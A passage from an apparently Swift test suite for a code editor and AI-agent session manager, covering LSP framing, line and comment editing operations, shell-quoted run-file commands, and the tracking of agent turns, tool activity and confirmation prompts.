        // garbage then a real message must still surface the real one.
        var d = LSPMessageFraming.Decoder()
        var buf = Data("Nonsense: 1\r\n\r\n".utf8)
        buf.append(LSPMessageFraming.encode(data(#"{"id":3}"#)))
        let out = d.feed(buf)
        runner.expect(out.count, equals: 1, "recovers to the next valid message")
        runner.expect(body(out, 0), equals: #"{"id":3}"#, "correct body")
    }

    runner.test("LSP zero-based positions become one-based display positions") {
        runner.expect(LSPPosition.toDisplayLine(0), equals: 1, "line 0 is line 1")
        runner.expect(LSPPosition.toDisplayColumn(0), equals: 1, "col 0 is col 1")
        runner.expect(LSPPosition.fromDisplayLine(1), equals: 0, "round trip")
        runner.expect(LSPPosition.fromDisplayLine(0), equals: 0, "never negative")
    }

    runner.test("unknown severity is treated as an error, not ignored") {
        runner.expect(LSPSeverity.name(1), equals: "error", "1 = error")
        runner.expect(LSPSeverity.name(2), equals: "warning", "2 = warning")
        runner.expect(LSPSeverity.name(3), equals: "info", "3 = info")
        runner.expect(LSPSeverity.name(4), equals: "hint", "4 = hint")
        runner.expect(LSPSeverity.name(nil), equals: "error", "absent = error")
        runner.expect(LSPSeverity.name(99), equals: "error", "unknown = error")
    }
}


runner.suite("editor-text-ops") {
    let doc = "alpha\nbravo\ncharlie\n"
    func at(_ line: Int, in text: String) -> NSRange {
        let lines = text.components(separatedBy: "\n")
        var loc = 0
        for i in 0..<line { loc += lines[i].count + 1 }
        return NSRange(location: loc, length: 0)
    }

    runner.test("a selection ending ON a newline does not drag in the next line") {
        // Whole-line selection: "alpha\n". The user means ONE line.
        let span = EditorTextOps.lineSpan(in: doc, for: NSRange(location: 0, length: 6))
        runner.expect(span.length, equals: 5, "span covers only 'alpha'")
        runner.expect((doc as NSString).substring(with: span), equals: "alpha", "text is alpha")
    }

    runner.test("move line down swaps with the next line and the selection follows") {
        let e = EditorTextOps.moveLine(doc, at(0, in: doc), .down)
        runner.expect(e?.text, equals: "bravo\nalpha\ncharlie\n", "alpha moved below bravo")
        // Selection must land ON alpha, or a second press moves something else.
        let sel = e!.selection
        runner.expect((e!.text as NSString).substring(with: sel), equals: "alpha", "selection followed the text")
    }

    runner.test("move line up is the exact inverse") {
        let down = EditorTextOps.moveLine(doc, at(0, in: doc), .down)!
        let back = EditorTextOps.moveLine(down.text, down.selection, .up)!
        runner.expect(back.text, equals: doc, "round trip restores the document")
    }

    runner.test("move up at the first line and down at the last are no-ops") {
        runner.expect(EditorTextOps.moveLine(doc, at(0, in: doc), .up) == nil, equals: true, "no line above the first")
        let last = NSRange(location: 12, length: 0)   // inside "charlie"
        runner.expect(EditorTextOps.moveLine(doc, last, .down) == nil, equals: true, "no line below the last")
    }

    runner.test("a file with NO trailing newline still moves its last line") {
        let d = "one\ntwo"
        let e = EditorTextOps.moveLine(d, at(0, in: d), .down)
        runner.expect(e?.text, equals: "two\none", "swapped without inventing a newline")
    }

    runner.test("copy line down inserts a copy and selects the COPY") {
        let e = EditorTextOps.copyLine(doc, at(0, in: doc), .down)
        runner.expect(e.text, equals: "alpha\nalpha\nbravo\ncharlie\n", "duplicated")
        runner.expect((e.text as NSString).substring(with: e.selection), equals: "alpha", "selection on the copy")
        runner.expect(e.selection.location, equals: 6, "the SECOND alpha, not the first")
    }

    runner.test("duplicate with an empty selection duplicates the line") {
        let e = EditorTextOps.duplicate(doc, at(1, in: doc))
        runner.expect(e.text, equals: "alpha\nbravo\nbravo\ncharlie\n", "line duplicated")
    }

    runner.test("duplicate with a real selection duplicates exactly that") {
        let e = EditorTextOps.duplicate("abcdef", NSRange(location: 1, length: 3))
        runner.expect(e.text, equals: "abcdbcdef", "bcd duplicated in place")
        runner.expect((e.text as NSString).substring(with: e.selection), equals: "bcd", "selection on the copy")
    }

    runner.test("toggle comment inserts at the COMMON indent, not column 0") {
        let code = "    if (x) {\n        go()\n    }\n"
        let e = EditorTextOps.toggleLineComment(code, NSRange(location: 0, length: (code as NSString).length), token: "//")
        runner.expect(e.text.contains("    // if (x) {"), equals: true, "outer line keeps its indent")
        runner.expect(e.text.contains("    //     go()"), equals: true, "inner line keeps its RELATIVE indent")
    }

    runner.test("a MIXED block comments fully rather than toggling per line") {
        let code = "// a\nb\n"
        let e = EditorTextOps.toggleLineComment(code, NSRange(location: 0, length: (code as NSString).length), token: "//")
        // The trailing newline survives: lineSpan deliberately excludes it,
        // so commenting a block never eats the document's final newline.
        runner.expect(e.text, equals: "// // a\n// b\n", "not all commented, so comment everything")
    }

    runner.test("a fully commented block uncomments, and round-trips") {
        let code = "let a = 1\nlet b = 2"
        let full = NSRange(location: 0, length: (code as NSString).length)
        let on = EditorTextOps.toggleLineComment(code, full, token: "//")
        runner.expect(on.text, equals: "// let a = 1\n// let b = 2", "commented with one space")
        let off = EditorTextOps.toggleLineComment(on.text, on.selection, token: "//")
        runner.expect(off.text, equals: code, "uncommenting restores the original exactly")
    }

    runner.test("blank lines inside a block are left alone") {
        let code = "a\n\nb"
        let e = EditorTextOps.toggleLineComment(code, NSRange(location: 0, length: 3), token: "#")
        runner.expect(e.text.components(separatedBy: "\n")[1], equals: "", "blank line untouched")
    }

    runner.test("comment tokens are per language, and unknown means no-op") {
        runner.expect(EditorTextOps.lineCommentToken(forExtension: "swift"), equals: "//", "swift")
        runner.expect(EditorTextOps.lineCommentToken(forExtension: "py"), equals: "#", "python")
        runner.expect(EditorTextOps.lineCommentToken(forExtension: "sql"), equals: "--", "sql")
        runner.expect(EditorTextOps.lineCommentToken(forExtension: "TS"), equals: "//", "case-insensitive")
        runner.expect(EditorTextOps.lineCommentToken(forExtension: "png") == nil, equals: true,
                      "unknown language inserts nothing rather than guessing")
    }
}


// MARK: - Block comments, brackets, selection expansion (2026-08-31 parity tranche)

runner.suite("editor-block-ops") {
    func r(_ l: Int, _ n: Int) -> NSRange { NSRange(location: l, length: n) }

    runner.test("block comment wraps the selection, and toggles back off") {
        let code = "let a = 1"
        let on = EditorTextOps.toggleBlockComment(code, r(4, 5), open: "/*", close: "*/")
        runner.expect(on.text, equals: "let /*a = 1*/", "wrapped in place")
        let off = EditorTextOps.toggleBlockComment(on.text, on.selection, open: "/*", close: "*/")
        runner.expect(off.text, equals: code, "unwrapping restores the original exactly")
    }

    runner.test("a loose selection around an existing block still un-comments") {
        // The user rarely selects flush to the delimiters; trimming is what
        // makes the second press do what they meant.
        let code = "  /*x*/  "
        let off = EditorTextOps.toggleBlockComment(code, r(0, 9), open: "/*", close: "*/")
        runner.expect(off.text, equals: "x", "trimmed match unwraps")
    }

    runner.test("an empty selection block-comments the whole line") {
        let e = EditorTextOps.toggleBlockComment("a\nbb\nc", r(2, 0), open: "/*", close: "*/")
        runner.expect(e.text, equals: "a\n/*bb*/\nc", "line span used when nothing is selected")
    }

    runner.test("block tokens are per language, and Python has none") {
        runner.expect(EditorTextOps.blockCommentTokens(forExtension: "swift")?.open, equals: "/*", "swift")
        runner.expect(EditorTextOps.blockCommentTokens(forExtension: "html")?.close, equals: "-->", "html")
        runner.expect(EditorTextOps.blockCommentTokens(forExtension: "lua")?.open, equals: "--[[", "lua")
        runner.expect(EditorTextOps.blockCommentTokens(forExtension: "py") == nil, equals: true,
                      "python: a triple-quote is a string literal, not a comment")
        runner.expect(EditorTextOps.blockCommentTokens(forExtension: "png") == nil, equals: true,
                      "unknown language inserts nothing rather than guessing")
    }

    runner.test("matching bracket respects nesting in both directions") {
        let code = "f(g(x), y)"
        runner.expect(EditorTextOps.matchingBracket(in: code, at: 1), equals: 9,
                      "the outer open reaches the LAST close, not the first")
        runner.expect(EditorTextOps.matchingBracket(in: code, at: 3), equals: 5, "inner pair")
        runner.expect(EditorTextOps.matchingBracket(in: code, at: 9), equals: 1, "backwards from the close")
        runner.expect(EditorTextOps.matchingBracket(in: code, at: 0) == nil, equals: true,
                      "not a bracket at all")
        runner.expect(EditorTextOps.matchingBracket(in: "f(x", at: 1) == nil, equals: true, "unbalanced")
    }

    runner.test("expand selection grows word → brackets → line → document") {
        let code = "let a = f(bcd, e)\nnext"
        // caret inside `bcd`
        let word = EditorTextOps.expandSelection(code, r(11, 0))
        runner.expect(word, equals: r(10, 3), "first press takes the word under the caret")
        let brackets = EditorTextOps.expandSelection(code, word!)
        runner.expect(brackets, equals: r(10, 6), "then the inside of the enclosing parens")
        let line = EditorTextOps.expandSelection(code, brackets!)
        runner.expect(line, equals: r(0, 17), "then the whole line")
        let all = EditorTextOps.expandSelection(code, line!)
        runner.expect(all, equals: r(0, 22), "then the document")
        runner.expect(EditorTextOps.expandSelection(code, all!) == nil, equals: true,
                      "and then it stops rather than reporting a no-op expansion")
    }

    runner.test("expand skips brackets that do not enclose the selection") {
        let code = "a(b) c"
        let e = EditorTextOps.expandSelection(code, r(5, 1))   // the `c`, outside the parens
        runner.expect(e, equals: r(0, 6), "goes straight to the line, not into a() ")
    }

    runner.test("expand on an empty document reports nothing") {
        runner.expect(EditorTextOps.expandSelection("", r(0, 0)) == nil, equals: true, "no crash, no span")
    }
}


runner.suite("run-active-file") {
    runner.test("known interpreters, and unknown means no command") {
        runner.expect(RunFileCommand.command(forPath: "/a/b.py"), equals: "python3 '/a/b.py'", "python")
        runner.expect(RunFileCommand.command(forPath: "/a/b.go"), equals: "go run '/a/b.go'", "go")
        runner.expect(RunFileCommand.command(forPath: "/a/B.JS"), equals: "node '/a/B.JS'", "case-insensitive")
        runner.expect(RunFileCommand.command(forPath: "/a/b.png") == nil, equals: true,
                      "no guess for a language with no single-file run")
        runner.expect(RunFileCommand.command(forPath: "/a/README") == nil, equals: true, "no extension")
    }

    runner.test("paths with spaces and quotes stay one argument") {
        runner.expect(RunFileCommand.command(forPath: "/a b/c.py"), equals: "python3 '/a b/c.py'",
                      "a space must not split the argument")
        runner.expect(RunFileCommand.shellQuoted("/a'b"), equals: "'/a'\\''b'",
                      "an embedded quote is escaped, not left to terminate the string")
    }
}


runner.suite("message-plain-text") {
    typealias K = MessagePlainText.BlockKind

    runner.test("prose and tool calls join; empties and noise drop out") {
        let out = MessagePlainText.joined([
            .text("  Hello there.  "),
            .toolCall(name: "Bash", input: "ls -la"),
            .text("   "),
            .unknown,
            .text("Done."),
        ])
        runner.expect(out, equals: "Hello there.\n\n$ Bash ls -la\n\nDone.",
                      "trimmed, joined by blank lines, blanks and unknowns skipped")
    }

    runner.test("a tool call with no input still names the tool") {
        runner.expect(MessagePlainText.text(forBlockKind: K.toolCall(name: "Read", input: nil)),
                      equals: "$ Read", "the command is still worth copying")
        runner.expect(MessagePlainText.text(forBlockKind: K.toolCall(name: "Read", input: "   ")),
                      equals: "$ Read", "whitespace-only input is no input")
    }

    runner.test("redacted thinking copies nothing") {
        runner.expect(MessagePlainText.text(forBlockKind: K.thinking("abc", redacted: true)) == nil,
                      equals: true, "encrypted by design — a placeholder would be copying our own UI")
        runner.expect(MessagePlainText.text(forBlockKind: K.thinking(" abc ", redacted: false)),
                      equals: "abc", "ordinary thinking copies as prose")
    }

    runner.test("a message with nothing readable yields an empty string") {
        runner.expect(MessagePlainText.joined([.unknown, .text("  ")]), equals: "",
                      "so the Copy command can disable itself rather than copying nothing")
    }
}


runner.suite("workspace-relative-path") {
    runner.test("ordinary paths, and a root with a trailing slash") {
        runner.expect(WorkspaceRelativePath.of("/a/b/src/x.ts", in: "/a/b"), equals: "src/x.ts", "plain")
        runner.expect(WorkspaceRelativePath.of("/a/b/src/x.ts", in: "/a/b/"), equals: "src/x.ts",
                      "a trailing slash on the root changes nothing")
        runner.expect(WorkspaceRelativePath.of("/a/b", in: "/a/b"), equals: "", "the root itself")
    }

    runner.test("a sibling that merely shares a name prefix is not inside") {
        runner.expect(WorkspaceRelativePath.of("/a/bc/d.ts", in: "/a/b") == nil, equals: true,
                      "without the separator check this would return 'c/d.ts'")
        runner.expect(WorkspaceRelativePath.of("/other/x.ts", in: "/a/b") == nil, equals: true, "elsewhere")
        runner.expect(WorkspaceRelativePath.of("/a/b/x.ts", in: "") == nil, equals: true, "no root")
    }
}


runner.suite("sidebar-collapse") {
    func next(_ w: CGFloat, _ c: Bool) -> Bool {
        SidebarCollapse.next(paneWidth: w, collapsed: c)
    }

    runner.test("collapses when the content is narrow, expands when it is wide") {
        runner.expect(next(100, false), equals: true, "55pt of content collapses")
        runner.expect(next(400, true), equals: false, "355pt of content expands")
        runner.expect(next(400, false), equals: false, "wide and open stays open")
    }

    runner.test("the deadband holds a decision that a single threshold would flip") {
        // Content between 110 and 150. Whichever way the pane is, it STAYS —
        // this is the band a one-threshold latch oscillated across, and each
        // oscillation was a SwiftUI update, a split-view re-form, and a
        // constraint invalidation.
        for width in [CGFloat(160), 175, 194] {
            runner.expect(next(width, true), equals: true, "\(width): collapsed stays collapsed")
            runner.expect(next(width, false), equals: false, "\(width): open stays open")
        }
    }

    runner.test("expanding needs more room than collapsing gave up") {
        // The load-bearing property: the width a COLLAPSE produces must not
        // by itself satisfy the expand test. Otherwise the loop returns.
        runner.expect(SidebarCollapse.expandAbove > SidebarCollapse.collapseBelow,
                      equals: true, "there is a deadband at all")
        let justCollapsed = SidebarCollapse.railWidth + SidebarCollapse.collapseBelow - 1
        runner.expect(next(justCollapsed, true), equals: true,
                      "the width collapsing produces does not re-expand")
    }

    runner.test("an unmeasured layout gets no vote") {
        runner.expect(next(0, false), equals: false, "zero width changes nothing")
        runner.expect(next(-1, true), equals: true, "nor does a negative one")
    }
}


runner.suite("constraint-pass-budget") {
    // ADR-0062 addendum 5 — the breaker's policy, pinned. AppKit raises once a
    // window has had more passes than views; the allowance must always sit
    // strictly under that, and never below a usable floor.
    runner.test("allowance is a margin under the view count") {
        runner.expect(ConstraintPassBudget.allowance(viewsInWindow: 401), equals: 401 - ConstraintPassBudget.margin,
                      "the 2026-08-18 window (401 views)")
        runner.expect(ConstraintPassBudget.allowance(viewsInWindow: 78), equals: 78 - ConstraintPassBudget.margin,
                      "the 2026-09-01 window (78 views)")
        runner.expect(ConstraintPassBudget.allowance(viewsInWindow: 401) < 401, "strictly under AppKit's limit")
    }
    runner.test("tiny windows keep the floor") {
        runner.expect(ConstraintPassBudget.allowance(viewsInWindow: 5), equals: ConstraintPassBudget.floor, "floor wins")
        runner.expect(ConstraintPassBudget.allowance(viewsInWindow: 0), equals: ConstraintPassBudget.floor, "even for zero")
    }
    runner.test("defers exactly past the allowance, never before") {
        let a = ConstraintPassBudget.allowance(viewsInWindow: 401)
        runner.expect(!ConstraintPassBudget.shouldDefer(transitionsInPass: a, viewsInWindow: 401), "at the allowance: forward")
        runner.expect(ConstraintPassBudget.shouldDefer(transitionsInPass: a + 1, viewsInWindow: 401), "one past: defer")
        runner.expect(!ConstraintPassBudget.shouldDefer(transitionsInPass: 1, viewsInWindow: 401), "a healthy pass is untouched")
    }
}

runner.suite("chat-tabs-migration") {
    // ADR-0107 — the chat strip moves off the key it shared with the editor.
    runner.test("the new key wins and nothing is written") {
        let r = ChatTabsMigration.resolve(newValue: ["a", "b"], legacyStringArray: ["z"])
        runner.expect(r.tabs, equals: ["a", "b"], "new key used")
        runner.expect(!r.writeNewKey && !r.removeLegacyKey, "no writes")
    }
    runner.test("a legacy chat list migrates once and frees the key") {
        let r = ChatTabsMigration.resolve(newValue: nil, legacyStringArray: ["a", "a", "b", ""])
        runner.expect(r.tabs, equals: ["a", "b"], "deduped, blanks dropped")
        runner.expect(r.writeNewKey && r.removeLegacyKey, "migrated and legacy removed")
    }
    runner.test("the editor's Data under the legacy key is never touched") {
        // The caller passes nil when stringArray(forKey:) finds Data there.
        let r = ChatTabsMigration.resolve(newValue: nil, legacyStringArray: nil)
        runner.expect(r.tabs.isEmpty && !r.writeNewKey && !r.removeLegacyKey, "nothing to do, nothing written")
    }
    runner.test("closing a tab selects its right neighbour, else the new last") {
        runner.expect(ChatTabsMigration.neighbour(after: "b", in: ["a", "b", "c"]), equals: "c", "right neighbour")
        runner.expect(ChatTabsMigration.neighbour(after: "c", in: ["a", "b", "c"]), equals: "b", "last falls back left")
        runner.expect(ChatTabsMigration.neighbour(after: "a", in: ["a"]), equals: nil, "nothing left")
        runner.expect(ChatTabsMigration.neighbour(after: "x", in: ["a", "b"]), equals: "b", "unknown id → last")
    }
}

runner.suite("session-feed-decode") {
    func d(_ name: String, _ json: String) -> SessionFeedEvent? {
        SessionFeedEvent.decode(name: name, data: Data(json.utf8))
    }
    runner.test("turn.registered with and without kind") {
        let a = d("turn.registered", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","startedAt":1000,"kind":"machine"}"#)
        runner.expect(a == .registered(sessionId: "s", turnId: "t", kind: "machine", startedAt: 1000), "with kind")
        let b = d("turn.registered", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","startedAt":1000}"#)
        runner.expect(b == .registered(sessionId: "s", turnId: "t", kind: nil, startedAt: 1000), "without kind")
    }
    runner.test("turn.ended maps outcomes, cancelled, and a missing cost") {
        runner.expect(d("turn.ended", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","outcome":"completed","costUsd":0.5}"#)
                      == .ended(sessionId: "s", turnId: "t", outcome: .completed, costUsd: 0.5), "completed with cost")
        runner.expect(d("turn.ended", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","outcome":"error"}"#)
                      == .ended(sessionId: "s", turnId: "t", outcome: .error, costUsd: nil), "error, no cost")
        runner.expect(d("turn.ended", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","outcome":"error","cancelled":true}"#)
                      == .ended(sessionId: "s", turnId: "t", outcome: .cancelled, costUsd: nil), "cancelled flag wins")
    }
    runner.test("confirm events and session.tree") {
        runner.expect(d("confirm.pending", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","toolUseId":"u","toolName":"Bash"}"#)
                      == .confirmPending(sessionId: "s", card: .init(turnId: "t", toolUseId: "u", toolName: "Bash")), "pending")
        let whole = d("confirm.pending", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","toolUseId":"u","toolName":"Bash","since":"2026-10-30T09:00:00Z","excerpt":"make a","whole":true,"reason":"r","raisedBy":"gated"}"#)
        runner.expect(whole == .confirmPending(sessionId: "s", card: .init(turnId: "t", toolUseId: "u", toolName: "Bash", since: "2026-10-30T09:00:00Z", excerpt: "make a", whole: true, raisedBy: "gated", reason: "r")),
                      "the event carries the row")
        runner.expect(d("confirm.pending", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","toolUseId":"u","toolName":"Bash","whole":"yes"}"#)
                      == .confirmPending(sessionId: "s", card: .init(turnId: "t", toolUseId: "u", toolName: "Bash")), "a field of another shape does not lose the card")
        runner.expect(d("confirm.resolved", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","toolUseId":"u","decision":"allow"}"#)
                      == .confirmResolved(sessionId: "s", turnId: "t", toolUseId: "u", decision: "allow"), "resolved")
        let tree = d("session.tree", #"{"marvinSessionId":"s","projectId":"p","tree":{"mode":"worktree","slug":"x","path":"/w","branch":"marvin/tab/x","base":"abc"}}"#)
        runner.expect(tree == .tree(sessionId: "s", tree: SessionTreeWire(mode: .worktree, slug: "x", path: "/w", branch: "marvin/tab/x", base: "abc")), "tree")
    }
    runner.test("how full the context of a tab is") {
        func row(_ context: String) -> [SessionWatchRowWire] {
            SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"working","context":\#(context)}]}"#.utf8)) ?? []
        }
        let high = #"{"tokens":142000,"window":200000,"band":"high","compacting":false}"#
        var ledger = SessionLedger()
        ledger.apply(snapshot: row("null"))
        runner.expect(ledger["s"] != nil && ledger["s"]?.context == nil, "nothing before the first answer")
        ledger.apply(snapshot: row(high))
        runner.expect(ledger["s"]?.context?.text ?? "", equals: "ctx 142K / 200K", "the words of the status bar")
        runner.expect(ledger["s"]?.context?.spoken ?? "", equals: "Context 142K / 200K. High \u{2014} decisions getting slow", "read aloud")
        let event = { (load: String) in d("session.context", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","context":\#(load)}"#) }
        if let full = event(#"{"tokens":150000,"window":200000,"band":"critical","compacting":true}"#) { ledger.apply(full) }
        runner.expect(ledger["s"]?.context?.band == .critical, "the feed's word counts at once")
        runner.expect(ledger["s"]?.context?.text ?? "", equals: "Summarising\u{2026}", "while the program makes room")
        ledger.apply(.ended(sessionId: "s", turnId: "t", outcome: .cancelled, costUsd: nil))
        runner.expect(ledger["s"]?.context?.text ?? "", equals: "ctx 150K / 200K", "only while a turn runs")
        for band in ["healthy", "climbing"] {
            ledger.apply(snapshot: row(#"{"tokens":9000,"window":200000,"band":"\#(band)","compacting":true}"#))
            runner.expect(ledger["s"]?.context != nil && ledger["s"]?.context?.text == nil, "\(band) needs no word")
        }
        runner.expect(row(#"{"tokens":190000,"window":200000,"band":"brimming"}"#).first?.context?.band == .critical, "a band this version does not know is worked out")
        runner.expect(event("7") == nil, "an event that cannot be read changes nothing")
    }
    runner.test("session.activity decodes the three states, tool name only for tool") {
        runner.expect(d("session.activity", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","state":"tool","tool":"Bash"}"#)
                      == .activity(sessionId: "s", turnId: "t", state: .tool, tool: "Bash"), "tool with name")
        runner.expect(d("session.activity", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","state":"writing"}"#)
                      == .activity(sessionId: "s", turnId: "t", state: .writing, tool: nil), "writing")
        runner.expect(d("session.activity", #"{"marvinSessionId":"s","projectId":"p","turnId":"t","state":"dancing"}"#) == nil, "unknown state → nil")
    }
    runner.test("an attach with no tab events changes no ledger entry") {
        var ledger = SessionLedger()
        ledger.apply(.attached, now: Date())
        runner.expect(ledger.entries.isEmpty, "attach invents no session")
    }
    runner.test("unknown names, heartbeats and malformed data are nil, never a throw") {
        runner.expect(d("announce.attached", #"{"projectId":"p"}"#) == .attached, "attached is the connect signal, not an ignored frame")
        runner.expect(d("turn.registered", "{not json") == nil, "malformed → nil")
        runner.expect(d("something.else", "{}") == nil, "unknown → nil")
    }
    runner.test("a watch snapshot decodes with every optional field absent") {
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle"}]}"#.utf8))
        runner.expect(rows?.count, equals: 1, "one row")
        runner.expect(rows?.first?.turn == nil && rows?.first?.tree == nil, "optionals nil")
    }
}

runner.suite("session-ledger") {
    let t0 = Date(timeIntervalSince1970: 1_000_000)
    runner.test("registered creates an unknown session live, and clears history flags") {
        var l = SessionLedger()
        l.ensure("s", draft: true)
        l.markInterrupted("s", true)
        l.apply(.registered(sessionId: "s", turnId: "t1", kind: "human", startedAt: 1_000_000_000), now: t0)
        let e = l["s"]!
        runner.expect(e.isLive && e.liveTurnId == "t1" && !e.interrupted && !e.isDraft, "live, not interrupted, not draft")
    }
    runner.test("ended clears live and every pending confirm, records outcome and cost") {
        var l = SessionLedger()
        l.apply(.registered(sessionId: "s", turnId: "t1", kind: nil, startedAt: 0), now: t0)
        l.apply(.confirmPending(sessionId: "s", card: .init(turnId: "t1", toolUseId: "u1", toolName: "Bash")), now: t0)
        l.apply(.confirmPending(sessionId: "s", card: .init(turnId: "t1", toolUseId: "u1", toolName: "Bash")), now: t0)
        runner.expect(l.needsYouCount, equals: 1, "pending is idempotent by toolUseId")
        l.apply(.ended(sessionId: "s", turnId: "t1", outcome: .completed, costUsd: 0.25), now: t0)
        l.apply(.ended(sessionId: "s", turnId: "t1", outcome: .completed, costUsd: 0.25), now: t0)
        let e = l["s"]!
        runner.expect(!e.isLive && e.needsYou == 0 && e.lastOutcome == .completed, "closed")
        runner.expect(e.costUsd, equals: 0.5, "cost accumulates per ended")
        runner.expect(l.needsYouCount, equals: 0, "nothing waiting")
    }
    runner.test("a new card can be answered at once, and what is known of it stays") {
        var l = SessionLedger()
        let full = PendingConfirmInfo(turnId: "t1", toolUseId: "u1", toolName: "Bash", since: "2026-10-30T09:00:00Z", excerpt: "make a", whole: true)
        l.apply(.registered(sessionId: "s", turnId: "t1", kind: nil, startedAt: 0), now: t0)
        l.apply(.confirmPending(sessionId: "s", card: .init(turnId: "t1", toolUseId: "u1", toolName: "Bash")), now: t0)
        runner.expect(l["s"]?.pendingConfirms["u1"]?.showsAll == false, "only its name is known")
        l.apply(.confirmPending(sessionId: "s", card: full), now: t0)
        runner.expect(l["s"]?.pendingConfirms["u1"]?.showsAll == true, "the feed says that the line is all of it")
        l.apply(.confirmPending(sessionId: "s", card: .init(turnId: "t1", toolUseId: "u1", toolName: "Bash")), now: t0)
        runner.expect(l["s"]?.pendingConfirms["u1"] ?? full, equals: full, "the chat on screen, which knows only the name, does not take it back")
        runner.expect(l["s"]?.pendingConfirms["u1"]?.showsAll == true, "so the answer stays there")
    }
    runner.test("a stale ended for an older turn does not close the newer one") {
        var l = SessionLedger()
        l.apply(.registered(sessionId: "s", turnId: "t2", kind: nil, startedAt: 0), now: t0)
        l.apply(.ended(sessionId: "s", turnId: "t1", outcome: .error, costUsd: nil), now: t0)
        runner.expect(l["s"]?.isLive == true, "still live")
    }
    runner.test("resolving an unknown confirm is a no-op; tree sets the mode") {
        var l = SessionLedger()
        l.apply(.confirmResolved(sessionId: "s", turnId: "t", toolUseId: "nope"), now: t0)
        runner.expect(l["s"]?.needsYou, equals: 0, "no-op")
        l.apply(.tree(sessionId: "s", tree: SessionTreeWire(mode: .worktree, slug: "x", path: "/w", branch: "b", base: "c")), now: t0)
        runner.expect(l["s"]?.mode == .worktree && l["s"]?.tree?.branch == "b", "mode + tree")
    }
    runner.test("a snapshot keeps a turn registered within the grace window, clears an older one") {
        var l = SessionLedger()
        l.apply(.registered(sessionId: "fresh", turnId: "t", kind: nil, startedAt: t0.timeIntervalSince1970 * 1000), now: t0)
        l.apply(.registered(sessionId: "old", turnId: "t", kind: nil, startedAt: (t0.timeIntervalSince1970 - 60) * 1000), now: t0)
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"fresh","state":"idle"},{"marvinSessionId":"old","state":"idle","cost":{"turns":2,"costUsd":1.5},"title":"Hello"}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0.addingTimeInterval(2), graceSeconds: 5)
        runner.expect(l["fresh"]?.isLive == true, "fresh kept live through the grace window")
        runner.expect(l["old"]?.isLive == false, "old cleared by the snapshot")
        runner.expect(l["old"]?.costUsd == 1.5 && l["old"]?.title == "Hello", "snapshot fields land")
    }
    runner.test("activity is per session, follows the live turn, and clears on ended / a new turn") {
        var l = SessionLedger()
        l.apply(.registered(sessionId: "a", turnId: "t1", kind: nil, startedAt: 0), now: t0)
        l.apply(.registered(sessionId: "b", turnId: "t9", kind: nil, startedAt: 0), now: t0)
        runner.expect(l["a"]?.brainState == "thinking" && l["b"]?.brainState == "thinking", "live with no word yet = thinking")
        l.apply(.activity(sessionId: "a", turnId: "t1", state: .tool, tool: "Bash"), now: t0)
        l.apply(.activity(sessionId: "b", turnId: "t9", state: .writing, tool: nil), now: t0)
        runner.expect(l["a"]?.brainState == "tool" && l["a"]?.activityLabel == "using Bash", "a uses Bash")
        runner.expect(l["b"]?.brainState == "writing" && l["b"]?.activityLabel == "writing", "b writes — independently")
        l.apply(.activity(sessionId: "a", turnId: "t0-stale", state: .writing, tool: nil), now: t0)
        runner.expect(l["a"]?.brainState == "tool", "activity for another turn is ignored")
        l.apply(.ended(sessionId: "a", turnId: "t1", outcome: .completed, costUsd: nil), now: t0)
        runner.expect(l["a"]?.brainState == "idle" && l["a"]?.activity == nil, "ended clears activity")
        l.apply(.activity(sessionId: "c", turnId: "t5", state: .thinking, tool: nil), now: t0)
        runner.expect(l["c"]?.isLive == true && l["c"]?.brainState == "thinking", "activity before registered still means live")
        l.apply(.registered(sessionId: "b", turnId: "t10", kind: nil, startedAt: 0), now: t0)
        runner.expect(l["b"]?.activity == nil && l["b"]?.brainState == "thinking", "a new turn starts over")
    }
    runner.test("what a running turn does now is kept beside the ledger, so it does not change it") {
        var l = SessionLedger(), a = SessionActivities()
        runner.expect(a.take(.activity(sessionId: "a", turnId: "t1", state: .tool, tool: "Bash"), ledger: l), equals: false, "the first word of a turn is the ledger's")
        l.apply(.registered(sessionId: "a", turnId: "t1", kind: nil, startedAt: 0), now: t0)
        let before = l
        runner.expect(a.take(.activity(sessionId: "a", turnId: "t1", state: .tool, tool: "Bash"), ledger: l), equals: true, "a known turn")
        runner.expect(l, equals: before, "the ledger stays as it is")
        runner.expect(a.applied(to: l["a"]!).activityLabel, equals: "using Bash", "the row says it")
        runner.expect(a.applied(to: l["a"]!).brainState, equals: "tool", "and so does the orb")
        runner.expect(a.take(.activity(sessionId: "a", turnId: "t0", state: .writing, tool: nil), ledger: l), equals: false, "another turn's is not taken")
        l.apply(.registered(sessionId: "a", turnId: "t2", kind: nil, startedAt: 0), now: t0)
        runner.expect(a.applied(to: l["a"]!).activityLabel == nil, "a new turn starts over")
        runner.expect(a.take(.activity(sessionId: "a", turnId: "t2", state: .writing, tool: nil), ledger: l), equals: true, "it is heard of")
        l.apply(.confirmPending(sessionId: "a", card: .init(turnId: "t2", toolUseId: "u", toolName: "Bash")), now: t0)
        runner.expect(SessionRowStateDeriver.derive(a.applied(to: l["a"]!)), equals: .needsYou(1), "a tab that needs the person says so, whatever its turn did last")
        l.apply(.ended(sessionId: "a", turnId: "t2", outcome: .error, costUsd: nil), now: t0)
        runner.expect(a.applied(to: l["a"]!), equals: l["a"]!, "after the end nothing of the turn is left, forgotten or not")
        a.forget("a")
        runner.expect(a, equals: SessionActivities(), "and forgotten")
    }
    runner.test("ADR-0124 — a snapshot carries graphUsage and the plan watermark; a stale list is flagged") {
        var l = SessionLedger()
